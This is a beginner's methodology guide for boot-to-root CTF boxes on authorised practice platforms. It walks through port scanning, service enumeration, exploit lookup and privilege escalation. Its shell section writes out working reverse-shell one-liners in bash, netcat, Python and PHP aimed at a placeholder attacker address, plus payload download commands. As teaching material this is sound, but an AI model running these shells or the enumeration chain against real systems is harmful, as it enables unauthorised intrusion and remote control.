# How to Approach a CTF — A Beginner's Methodology

A repeatable game plan for boot-to-root CTF boxes (Hack The Box, TryHackMe, PicoCTF, Vulnhub). The goal here isn't fancy exploits — it's a **method** you run every single time so you never stare at a blank screen wondering what to do next.

> **Scope.** Everything here is for CTF platforms and machines **you own or are explicitly authorized to test** (HTB, THM, your own lab). Running these tools against systems you don't have permission to test is illegal. A CTF box is permission; a stranger's server is not.

---

## The loop (memorize this)

```
ENUMERATE → RESEARCH → EXPLOIT → FOOTHOLD → ENUMERATE AGAIN → PRIVESC
```

The single biggest beginner mistake is not enumerating enough. **"Enumerate harder"** is the oldest advice in the game for a reason. When you're stuck, you almost never need a new exploit — you need to go back and look at something you skipped.

---

## Table of Contents
1. [Setup & first contact](#1-setup--first-contact)
2. [Port scanning (RustScan → Nmap)](#2-port-scanning-rustscan--nmap)
3. [Reading the scan: what catches the eye](#3-reading-the-scan-what-catches-the-eye)
4. [Is this service old & exploitable?](#4-is-this-service-old--exploitable)
5. [Service-by-service enumeration](#5-service-by-service-enumeration)
6. [Port knocking (when everything looks closed)](#6-port-knocking-when-everything-looks-closed)
7. [Getting a shell: listeners & reverse shells](#7-getting-a-shell-listeners--reverse-shells)
8. [Stabilize your shell](#8-stabilize-your-shell)
9. [Privilege escalation & lateral movement](#9-privilege-escalation--lateral-movement)
10. [The one-page checklist](#10-the-one-page-checklist)

---

## 1. Setup & first contact

### Where you attack *from* vs. what you attack
You run your tools **from** an attacking machine, **against** a target machine. Those are two different computers:
- On **TryHackMe**, the **AttackBox** (an in-browser Kali machine) is your attacker; the **lab machine / target** is what you're hacking. HTB gives you a similar **Pwnbox**.
- Or use **your own VM** over the platform's VPN — more flexible, and yours to customize. Both options work when you're starting out; pick whichever is less friction today.

**Default pick: Kali Linux** — it comes preloaded with nearly every tool in this guide, so there's nothing to install. Other options depending on the kind of work:
- **Red team (offense):** Kali (default), **ParrotOS** (similar, lighter), BlackArch (advanced).
- **Blue team (defense/analysis):** **Security Onion** (network monitoring), REMnux (malware), SIFT (forensics).
- **Purple team (both):** Kali/Parrot plus blue-team tooling side by side.

For CTFs you want **red-team** — so **Kali** unless you have a reason not to.

### Set your target IP (and put it in /etc/hosts)
Set a shell variable for the target. You'll reference the target dozens of times during enumeration, and `$IP` keeps that fast — type `$IP` instead of the full address every command:
```bash
export IP=10.10.10.10          # change to your box
echo $IP
```
> Heads-up: `$IP` only exists in **your current shell**. Most scripts, exploits, and config files you copy from the internet have a hard-coded address or a placeholder — you'll still paste the **literal IP** into those. The variable is a speed trick for the commands *you* type, not a global setting.

Then **map the IP to a hostname in `/etc/hosts`** so you don't have to keep typing/looking up the raw IP — especially in the browser:
```bash
echo "$IP  target.thm" | sudo tee -a /etc/hosts
```
Now `http://target.thm` works in your browser and tools instead of the bare IP. (Many boxes *require* a hostname anyway — some web apps only respond to a name, not an IP.) Edit `/etc/hosts` by hand to remove it when you're done with the box.

### First contact
Confirm it's alive and get a first hint from the TTL:
```bash
ping -c 2 $IP
```
Rough TTL tell: **~64 = Linux**, **~128 = Windows**. Not gospel, but a starting guess.

### Two quick notes before you dig in
- **Wordlists may need unzipping first.** The famous `rockyou.txt` ships compressed on Kali:
  ```bash
  sudo gunzip /usr/share/wordlists/rockyou.txt.gz   # one-time, unzips in place
  ls /usr/share/wordlists/                           # see what's there
  ```
  Bigger collections live in **SecLists** (`/usr/share/seclists/`, or `sudo apt install seclists`).
- **You don't have to memorize any tool.** Every one here has `--help`, a `man` page, and tons of **written walkthroughs and video tutorials** online. When you hit a new tool, look up a 5-minute walkthrough — that's how everyone learns them.

### Work with multiple terminals
You'll frequently need **more than one terminal open at once** — the classic case is a **listener running in one terminal while you type commands in another** (you can't do both in a single window, because the listener takes the terminal over while it waits). Two ways:

- **Quick way — new tab/window:** in Kali's terminal, `Ctrl+Shift+T` opens a new tab, `Ctrl+Shift+N` a new window. Switch tabs with `Ctrl+Page Up/Down`.
- **Pro way — tmux** (one window split into panes, so the listener sits *under* your working pane):
  ```
  tmux                 # start it
  Ctrl+b  then  "      # split horizontally (new pane underneath)
  Ctrl+b  then  %      # split vertically (side by side)
  Ctrl+b  then  arrow  # move between panes
  Ctrl+b  then  c      # new window (tab);  Ctrl+b then n/p to switch
  Ctrl+b  then  d      # detach (session keeps running in background)
  ```
  tmux also means a dropped VPN won't kill your shells — a big deal on long boxes.

### Take notes — seriously
Keep a running log for **every** box: open ports, service versions, credentials found, what you tried, what worked. You *will* forget, and good notes are the difference between solving and spinning.
- Note tools: a plain `.md` file, **Obsidian**, **CherryTree**, or Notion.
- **Pipe/save every scan to a file** so you can re-read it later instead of re-running it:
  ```bash
  nmap -sC -sV -oN nmap_initial.txt $IP     # -oN writes normal output to a file
  whatweb http://$IP | tee whatweb.txt       # tee = show on screen AND save
  ```
  Make a folder per box (`mkdir boxname && cd boxname`) and dump all output there.

---

## 2. Port scanning (RustScan → Nmap)

**Why two tools?** RustScan is *fast* — it finds open ports in seconds. Nmap is *thorough* — it identifies what's running on them. Use RustScan to find the doors, Nmap to inspect them.

### Step 1 — RustScan finds open ports fast
```bash
rustscan -a $IP
```
It blasts all 65,535 ports and tells you which are open. (RustScan can auto-pipe into Nmap, but doing it in two steps is clearer when learning.)

### Step 2 — Nmap inspects those ports deeply
Take the open ports RustScan found (say 22, 80, 445) and feed them to Nmap:

```bash
nmap -p 22,80,445 -sC -sV -oN nmap_initial.txt $IP
```

What the flags mean:
- `-p 22,80,445` — only scan these ports (fast, because you already know them)
- `-sV` — **version detection** (this is the money flag — it tells you *exactly* what software and version)
- `-sC` — run the **default NSE scripts** (grabs banners, anonymous FTP, SMB info, etc.)
- `-oN nmap_initial.txt` — save output to a file (always save your scans)
- **Shortcut:** `-sC` and `-sV` can be combined as **`-sCV`**

### Don't skip: full-port + UDP
A service hiding on a high port is a classic CTF trick. If you used RustScan you've got all TCP ports. For a pure-Nmap full scan:

```bash
nmap -p- -oN nmap_allports.txt $IP        # all 65535 TCP ports
nmap -sU --top-ports 20 -oN nmap_udp.txt $IP   # top UDP ports (SNMP, TFTP, etc.)
```

UDP is slow and easy to forget — but SNMP (161) and TFTP (69) have handed out many a foothold.

---

## 3. Reading the scan: what catches the eye

Go down the open-port list and ask "what is this, and what can I do with it?" Common ones:

| Port | Service | First instinct |
|---|---|---|
| 21 | FTP | Try **anonymous login**; note the version |
| 22 | SSH | Note version; you'll likely come back here *with* creds |
| 23 | Telnet | Cleartext; banner, default creds |
| 25 | SMTP | User enumeration (VRFY) |
| 53 | DNS | Zone transfer, subdomains |
| 80 / 443 | HTTP(S) | **Almost always the way in** — enumerate hard |
| 110/143 | POP3/IMAP | Mail creds if you find them |
| 139/445 | SMB | **Null/anonymous shares**, enum4linux |
| 161 | SNMP (UDP) | `snmpwalk` with `public` string |
| 3306 | MySQL | Default creds, remote login |
| 3389 | RDP | Windows; creds you find elsewhere |
| 5985 | WinRM | Windows remote shell *with* creds (evil-winrm) |
| 8080/8000 | Alt HTTP | Dev apps, admin panels |

**Rules of thumb:**
- A **web port is the way in ~80% of the time** on beginner boxes. Start there.
- Ports like SSH/RDP/WinRM are usually **exits, not entries** — you get creds elsewhere, then log in through them.
- Anything **weird or non-standard** (a service on port 1337, an unknown banner) is there on purpose. Look closer.

---

## 4. Is this service old & exploitable?

This is the skill that separates "stuck" from "in." For every service + version Nmap reports:

### A. Read the exact version string
`vsftpd 2.3.4`, `Apache 2.4.49`, `ProFTPD 1.3.5`, `Samba 3.0.20` — the version number is everything.

### B. Search local exploit DB
```bash
searchsploit vsftpd 2.3.4
searchsploit apache 2.4.49
```
`searchsploit` is an offline copy of Exploit-DB. If it names an exploit, you can copy it out with `searchsploit -m <id>`.

### C. Google it — this is non-negotiable
Literally search:
```
vsftpd 2.3.4 exploit
apache 2.4.49 cve
proftpd 1.3.5 vulnerability
```
Good phrases: `<software> <version> exploit`, `<software> <version> CVE`, `<software> <version> github poc`, `<software> <version> rce`.

### How to tell a version is "old and interesting"
- Nmap/searchsploit flags a **named CVE** for it.
- The version is **years behind** the current release (quick Google of "latest `<software>` version").
- There's a **public PoC on GitHub/Exploit-DB** — if someone wrote the exploit for you, it's a candidate.
- The banner brags about the version at all — modern hardened software usually hides it.

> **Mindset:** you are not expected to *discover* vulnerabilities as a beginner. You're expected to **recognize known ones** and use published exploits. Googling the version is the actual job.

---

## 5. Service-by-service enumeration

### HTTP / HTTPS (80, 443, 8080…) — your main hunting ground
Always, in order:

**1. Just look at it.** Open `http://$IP` in a browser. Read the page. View source (`Ctrl-U`) — comments and paths hide here.

**2. Fingerprint it:**
```bash
whatweb http://$IP
curl -I http://$IP          # headers: server, tech, redirects
```

**3. Directory / file brute force** — find hidden pages:
```bash
# feroxbuster (recursive, fast — great default)
feroxbuster -u http://$IP -w /usr/share/wordlists/dirb/common.txt

# gobuster (classic)
gobuster dir -u http://$IP -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x php,txt,html

# ffuf (fuzzing, very flexible)
ffuf -u http://$IP/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt
```
Add extensions that match the stack (`-x php` for PHP, `.aspx` for IIS, etc.).

**4. Check the obvious files:** `/robots.txt`, `/.git/`, `/backup`, `/admin`, `/uploads`.

**5. Vuln-scan the app:**
```bash
nikto -h http://$IP
```
If it's a known CMS (WordPress, Joomla, Drupal), use the specific tool: `wpscan --url http://$IP`.

**6. Virtual hosts / subdomains** — if the page mentions a hostname, add it to `/etc/hosts` and fuzz vhosts:
```bash
echo "$IP  box.htb" | sudo tee -a /etc/hosts
ffuf -u http://$IP -H "Host: FUZZ.box.htb" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

### SSH (22)
You rarely *break into* SSH directly — you find a key or password elsewhere, then use it.
```bash
nc -nv $IP 22            # grab the banner / version
ssh user@$IP             # it'll show allowed auth methods
ssh -v user@$IP          # verbose: see if it offers publickey/password
```
- If you found a **private key** (`id_rsa`): `chmod 600 id_rsa` then `ssh -i id_rsa user@$IP`.
- Password auth enabled + a username + a weak-creds hint → maybe worth a limited `hydra` try (CTF-dependent; don't brute real services).

### FTP (21)
```bash
nc -nv $IP 21                 # banner / version
ftp $IP                       # then try user: anonymous, pass: (blank or anything)
```
- **Anonymous login** is the first thing to try — tons of boxes leave it open.
- Once in: `ls -la`, `get <file>` to download, `put` if writable (upload a webshell?).
- Note the version and `searchsploit` it (e.g., vsftpd 2.3.4, ProFTPd).

### SMB (139/445)
Windows (and Linux Samba) file sharing — a goldmine for null sessions.
```bash
# List shares anonymously
smbclient -L //$IP/ -N

# Connect to a share
smbclient //$IP/share -N

# All-in-one enumeration
enum4linux -a $IP
netexec smb $IP -u '' -p ''        # (formerly crackmapexec) null session
netexec smb $IP --shares -u 'guest' -p ''
```
Look for readable shares, usernames, password policies, and files left behind.

### DNS (53)
```bash
dig axfr box.htb @$IP             # zone transfer (sometimes wide open)
dnsenum box.htb
```

### SNMP (161/UDP)
```bash
snmpwalk -v2c -c public $IP       # 'public' is the default community string
```
Can leak processes, users, installed software, even credentials.

---

## 6. Port knocking (when everything looks closed)

Sometimes a port (often SSH) is **firewalled until you "knock"** on a secret sequence of ports in order. Signs: a box with almost nothing open, or a config file / hint mentioning `knockd` or a sequence like `7000,8000,9000`.

Find the sequence (often in a readable `/etc/knockd.conf` you got via another service), then:
```bash
# Using the knock client
knock $IP 7000 8000 9000

# Or manually with nmap/nc, in order
for p in 7000 8000 9000; do nmap -Pn --max-retries 0 -p $p $IP; done

# Then re-scan — the hidden port should now be open
nmap -p 22 $IP
```

If a port appears *after* knocking, you found it.

---

## 7. Getting a shell: listeners & reverse shells

A **reverse shell** = the target connects *back to you*. You set up a **listener** first, then trigger the target to connect.

### Step 1 — Start a listener on your machine
```bash
nc -lvnp 4444
```
- `-l` listen, `-v` verbose, `-n` no DNS, `-p 4444` port. Pick any high port you control.
- Find your own IP (the VPN/tun0 one on HTB/THM): `ip a | grep tun0`.
- **This takes over the terminal while it waits** — so run it in one terminal and use a **second terminal** (new tab or a tmux pane, see §1) to trigger the shell. One listens, one acts.

**Delivering files to the target** (payloads, `linpeas.sh`, exploits): host them from your machine with a quick **python3** web server, then pull them on the target:
```bash
# On YOUR machine, in the folder holding the files:
python3 -m http.server 80
# On the TARGET (once you have any command execution):
wget http://YOUR_IP/linpeas.sh      # or: curl -O http://YOUR_IP/linpeas.sh
```
(This needs yet another terminal — hence tmux. The python3 server also takes over its terminal while running.)

### Step 2 — Fire a reverse shell from the target
You run **one** of these *on the target* (via a web RCE, a file upload, a command injection, etc.). Replace `YOUR_IP` and `4444`:

```bash
# Bash
bash -i >& /dev/tcp/YOUR_IP/4444 0>&1

# Netcat (if -e is available)
nc YOUR_IP 4444 -e /bin/bash

# Netcat (no -e: mkfifo trick)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc YOUR_IP 4444 >/tmp/f

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("YOUR_IP",4444));[os.dup2(s.fileno(),f) for f in(0,1,2)];import pty;pty.spawn("/bin/bash")'

# PHP (common on web boxes)
php -r '$s=fsockopen("YOUR_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'
```

> Tip: **revshells.com** generates these for any language/port and is the go-to reference. Memorize the Bash and the mkfifo one; they work most often.

When it lands, your `nc` listener turns into a shell on the target. You're in.

---

## 8. Stabilize your shell

A raw reverse shell is fragile — no tab-complete, Ctrl-C kills it, no arrow keys. Upgrade it immediately:

```bash
# 1. Spawn a proper PTY
python3 -c 'import pty;pty.spawn("/bin/bash")'

# 2. Background it
Ctrl-Z

# 3. Fix your local terminal, then foreground
stty raw -echo; fg
# (press Enter twice)

# 4. Set terminal type
export TERM=xterm
```
Now you have tab-completion, Ctrl-C that doesn't kill the shell, and command history.

---

## 9. Privilege escalation & lateral movement

You landed as a low-priv user (`www-data`, a service account). Goal: become **root** (Linux) or **SYSTEM/Administrator** (Windows). **Enumerate again** — same mindset, new vantage point.

### First manual checks (Linux)
```bash
whoami; id              # who am I, what groups
sudo -l                 # can I run anything as root? (HUGE — check first)
cat /etc/passwd         # users with shells
find / -perm -4000 -type f 2>/dev/null   # SUID binaries (privesc candidates)
crontab -l; cat /etc/crontab             # scheduled jobs you might hijack
uname -a                # kernel version → kernel exploit?
ls -la /home/*          # other users' files, SSH keys, notes
```

The big wins for beginners:
- **`sudo -l`** shows a command you can run as root → check **GTFOBins** for how to abuse it.
- **SUID binary** that's unusual → GTFOBins again.
- **Writable cron job** running as root → put your payload in it.
- **Credentials in files** (configs, history, `.bash_history`) → reuse them.

### Automated enumeration
```bash
# Linux
./linpeas.sh            # the standard — downloads & flags everything
# Windows
.\winPEAS.exe
```
LinPEAS/WinPEAS highlight likely privesc paths in red/yellow. Read its output top to bottom.

### GTFOBins — your privesc cheat sheet
**gtfobins.github.io** — look up any binary you can run as root/SUID (e.g., `find`, `vim`, `python`) and it shows the exact command to pop a root shell. For Windows, **LOLBAS**.

### Lateral movement (the concept)
On bigger networks you don't go straight to the top — you move **sideways** first:
- Found user **bob**'s password? Try it on **other services and other machines** (password reuse is everywhere).
- Creds for one box might open SSH/SMB/WinRM on the *next* box.
- Tools: `netexec` to spray creds across hosts, SSH pivoting / `chisel` for tunneling into deeper subnets.

On a single CTF box, "lateral" usually means **user → another user → root**, not just straight to root.

---

## 10. The one-page checklist

```
[ ] Pick attacker (Kali: AttackBox/Pwnbox or own VM) ; mkdir boxname ; start notes
[ ] export IP=...   ; add to /etc/hosts ; ping ; TTL guess (64 Linux / 128 Windows)
[ ] rustscan -a $IP           → open ports
[ ] nmap -p<ports> -sC -sV -oN nmap.txt $IP
[ ] nmap -p- (full)  +  nmap -sU --top-ports 20 (UDP)
[ ] For EACH service: note exact version
[ ] searchsploit <service> <version>   + GOOGLE "<service> <version> exploit/cve"
[ ] HTTP: browser + view-source + whatweb + feroxbuster/gobuster + nikto + robots.txt
[ ] FTP: anonymous login? version?
[ ] SSH: banner/version, auth methods, got a key?
[ ] SMB: smbclient -L -N , enum4linux -a , netexec null session
[ ] UDP/SNMP: snmpwalk -c public
[ ] Nothing open? → think port knocking
[ ] Found a known exploit → get foothold
[ ] Listener: nc -lvnp 4444   → reverse shell (bash / mkfifo / python)
[ ] Stabilize shell (python pty → stty raw -echo; fg → export TERM=xterm)
[ ] whoami; id; sudo -l; SUID; crontab; uname -a; read files
[ ] linpeas.sh   → GTFOBins for anything interesting
[ ] Creds found? reuse everywhere (lateral)
[ ] root / SYSTEM → grab the flag
```

---

## When you're stuck (and you will be)
1. **Re-read every scan output** — the answer is usually something you glossed over.
2. **Enumerate the thing you skipped** — the weird port, the UDP service, the subdomain.
3. **Google the exact version** again, plus any unusual string on the box.
4. **Rabbit holes are real** — if something feels like a dead end after real effort, note it and move on; come back later.

## Practice platforms
- **PicoCTF** — pure beginner, no VPN hassle.
- **TryHackMe** — guided rooms with hints; best starting point for boxes.
- **Hack The Box** (+ HTB Academy) — less hand-holding; "Starting Point" track is made for this workflow.
- **OverTheWire (Bandit)** — learn the Linux/SSH basics these all assume.

*Remember: a CTF box is your permission slip. Nothing here goes near a system you don't own or aren't authorized to test.*
